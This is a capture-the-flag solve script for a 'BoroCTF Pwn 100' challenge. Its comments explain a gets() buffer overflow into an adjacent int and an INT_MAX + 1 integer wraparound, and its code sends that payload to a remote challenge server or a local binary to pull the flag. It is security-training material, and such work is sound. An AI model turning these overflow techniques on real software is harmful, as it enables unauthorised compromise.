#!/usr/bin/env python3
# Jin Sakai (BoroCTF Pwn 100). Two integer/overflow logic bugs in boss.c.
#
# Phase 1: struct {char buffer[32]; int samurai_hp;}; gets(buffer) overflows
#   the adjacent int. Need samurai_hp <= 0 to TRANSITION -> 32 filler bytes
#   then set the int to 0xffffffff (-1).
# Phase 2: samurai_hp = INT_MAX; menu 3->1->2 reaches "amount" (must be >0),
#   then samurai_hp += amount; need result == INT_MIN. INT_MAX + 1 wraps to
#   INT_MIN, so amount = 1 -> WIN, prints flag.
#
# Remote is wrapped by server.py: it renders ANSI screens (no PROMPT| markers)
# and forwards one stdin line per boss prompt. We just send the lines blindly
# with small delays. Local (raw boss) uses the PROMPT| protocol.
import socket, struct, time, re, sys

HOST, PORT = "w4owkcjzvv0e.boroctf.com", 53217

def solve_remote():
    s = socket.create_connection((HOST, PORT), timeout=15)
    s.settimeout(3)
    def drain():
        buf = b""
        try:
            while True:
                d = s.recv(8192)
                if not d: break
                buf += d
        except socket.timeout:
            pass
        return buf
    drain()
    s.sendall(b"A"*32 + struct.pack("<I", 0xffffffff) + b"\n"); time.sleep(2); drain()
    s.sendall(b"3\n"); time.sleep(1); drain()   # Use Item
    s.sendall(b"1\n"); time.sleep(1); drain()   # Health Potion
    s.sendall(b"2\n"); time.sleep(1); drain()   # Target: The Beast
    s.sendall(b"1\n"); time.sleep(2)            # amount = 1 -> INT_MAX+1 = INT_MIN
    txt = drain().decode(errors="replace")
    s.close()
    fl = re.findall(r"boroCTF\{[^}]*\}", txt)
    print("FLAG:", fl[0] if fl else "NONE")
    return fl[0] if fl else None

def solve_local():
    from pwn import process, p32
    io = process("./boss")
    io.recvuntil(b"PROMPT|"); io.sendline(b"A"*32 + p32(0xffffffff))
    io.recvuntil(b"PROMPT|"); io.sendline(b"3")
    io.recvuntil(b"PROMPT|"); io.sendline(b"1")
    io.recvuntil(b"PROMPT|"); io.sendline(b"2")
    io.recvuntil(b"PROMPT|"); io.sendline(b"1")
    print(io.recvall(timeout=5).decode(errors="replace"))
    io.close()

if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "local":
        solve_local()
    else:
        solve_remote()
